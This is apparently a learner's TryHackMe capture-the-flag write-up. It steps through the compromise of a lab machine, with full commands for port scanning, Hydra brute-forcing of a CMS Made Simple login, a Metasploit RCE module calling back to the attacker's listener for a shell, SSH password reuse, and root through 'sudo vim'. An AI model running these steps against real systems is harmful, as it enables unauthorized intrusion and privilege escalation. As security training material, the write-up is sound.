# EasyCTF ♡
(edited by gpt)
original summary:
https://pastebin.com/f1gvzFXR

### room link
https://tryhackme.com/room/easyctf

### reconnaissance

started off with a full nmap scan to see what ports were open and what services were running

```bash
nmap -sV -sC -p- -T4 10.66.157.109
```

this returned 3 open ports:

| port | service | version |
|---|---|---|
| 21 | ftp | vsftpd 3.0.3 |
| 80 | http | Apache 2.4.18 |
| 2222 | ssh | OpenSSH 7.2p2 |

a couple of things caught my attention:

- FTP allowed anonymous login, although i couldn't get a directory listing due to a timeout.
- HTTP was showing the default Apache Ubuntu page.
- SSH was running on a non-standard port (2222).
- `robots.txt` revealed `/openemr-5_0_1_3`.

i also checked the page source for anything interesting, but didn't find much there.

### enumeration

next up was directory enumeration! i decided to use Gobuster with the `big.txt` wordlist from DIRB.

```bash
gobuster dir -u http://10.66.157.109/ -w /usr/share/dirb/wordlists/big.txt
```

one of the directories i found was `/simple/`.

after visiting it, i discovered that the website was running CMS Made Simple version **2.2.8**.

a quick search for vulnerabilities turned up some interesting results, including an authenticated RCE vulnerability.

while exploring the CMS, i also stumbled across a blog post written by a user named `mitch`, which gave me a potential username to work with!

### gaining credentials

instead of manually going through everything, i decided to see whether i could get lucky with Hydra and rockyou.

```bash
hydra -l mitch -P /root/Desktop/Tools/wordlists/rockyou.txt 10.66.157.109 http-post-form "/simple/admin/login.php:username=^USER^&password=^PASS^&loginsubmit=Submit:User name or password incorrect"
```

and yay!! it worked ♡

```text
Username: mitch
Password: secret
```

i also checked out the anonymous FTP service earlier, but it turned out to be an unnecessary detour since i'd already found another way forward.

### exploitation

now that i had valid CMS credentials, i could move on to the authenticated RCE vulnerability.

i decided to use Metasploit for this, loading the following module:

```text
use exploit/multi/http/cmsms_object_injection_rce
```

then configured the options:

```text
set RHOSTS 10.66.157.109
set RPORT 80
set TARGETURI /simple/
set USERNAME mitch
set PASSWORD secret
set LHOST 10.66.65.53
set LPORT 4444
run
```

after running the exploit, i successfully gained a shell on the target!

### user flag

once i had access, i started exploring the `www-data` environment to see if there was anything useful lying around.

there weren't any particularly obvious leads, so i decided to try reusing the credentials i'd already found against SSH.

remembering that SSH was running on port 2222, i connected with:

```bash
ssh mitch@10.66.157.109 -p 2222
```

surprisingly, the credentials worked here too!

i now had an SSH session as `mitch` and was able to locate and retrieve `user.txt` mrrp meow meow (chatgpt edited some weird ^_^ stuff so i just put in meows instead)

### privilege escalation

now for the part i was a little less familiar with!

i started looking around for potential privilege escalation opportunities, first checking for SUID binaries and then checking my sudo permissions.

```bash
sudo -l
```

this revealed that `mitch` was allowed to execute Vim with root privileges.

after looking into Vim's built-in functionality, i realised that i could spawn a shell directly from the editor.

so i launched Vim using sudo:

```bash
sudo vim
```

and entered:

```vim
:shell
```

and there we go!! a root shell ♡

from there, i navigated to `/root/` and retrieved the `root.txt` flag.

### done!! ☆

that was EasyCTF! honestly, getting initial access was pretty straightforward, but the privilege escalation part was where i had to do a little more digging.

still getting used to the whole post-exploitation side of things, but i'm making progress! hopefully the medium rooms will give me some more practice with Linux privilege escalation and figuring things out without needing to look everything up.

tankies for reading!! <3
(edited by gpt but methods used by me wasn't guided by AI except for hydra command and fixing metasploit errors at all (therefore why i have no medium progress so far because im lazy to use my brain, i can do it it's just the post exploitation part with privilege escalation is a bit hard and they intentionally make these boxes unrealistic)